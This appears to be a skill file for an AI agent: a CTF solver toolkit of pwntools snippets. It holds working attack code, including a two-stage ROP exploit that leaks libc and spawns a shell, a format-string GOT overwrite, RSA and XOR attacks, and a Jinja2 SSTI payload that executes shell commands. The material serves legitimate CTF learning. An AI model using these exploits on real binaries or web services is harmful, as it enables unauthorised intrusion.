---
name: cybersecurity-ctf-solver
description: CTF toolkit with pwntools, format string exploits, RSA attacks, SSTI, XOR analysis
tags: [ctf, pwntools, exploit, pwn, crypto, rsa, web, binary, reverse-engineering]
tier: on-demand
version: 1.0.0
---

# CTF Solver Toolkit

## pwntools Quickstart
```python
from pwn import *

p = process('./challenge')           # Local
p = remote('ctf.example.com', 1337)  # Remote
elf = ELF('./challenge')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
log.info(hex(elf.symbols['main']))
log.info(hex(elf.got['puts']))
```

## Buffer Overflow + ROP
```python
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]

# Stage 1: leak libc via puts(puts@got)
payload = flat(b'A'*offset, pop_rdi, elf.got['puts'],
               elf.plt['puts'], elf.symbols['main'])
p.sendlineafter(b'Input: ', payload)
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.symbols['puts']

# Stage 2: system('/bin/sh')
bin_sh = next(libc.search(b'/bin/sh'))
payload2 = flat(b'A'*offset, ret_gadget, pop_rdi, bin_sh, libc.symbols['system'])
p.sendlineafter(b'Input: ', payload2)
p.interactive()
```

## Format String (GOT overwrite)
```python
from pwnlib.fmtstr import fmtstr_payload
writes = {elf.got['exit']: elf.symbols['win']}
payload = fmtstr_payload(offset, writes)
```

## RSA Attacks
```python
from Crypto.Util.number import long_to_bytes
import gmpy2

# Small e=3
m, exact = gmpy2.iroot(c, 3)
if exact: print(long_to_bytes(int(m)))

# Wiener (small d)
import owiener
d = owiener.attack(e, n)
if d: print(long_to_bytes(pow(c, d, n)))
```

## XOR Bruteforce
```python
def score(text: bytes) -> float:
    freq = b' etaoinshrdlu'
    return sum(c in freq for c in text.lower())

for key in range(256):
    dec = bytes(b ^ key for b in ciphertext)
    if score(dec) > 10: print(f'Key {key}: {dec}')
```

## SSTI Payloads
```
Detection: {{7*7}} -> 49 (Jinja2)
Jinja2 RCE:
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

## Tips
- checksec ./binary — check NX, PIE, RELRO, canary
- strings ./binary | grep -i flag — quick win check
- ROPgadget --binary ./vuln — find gadgets
- ltrace / strace — trace calls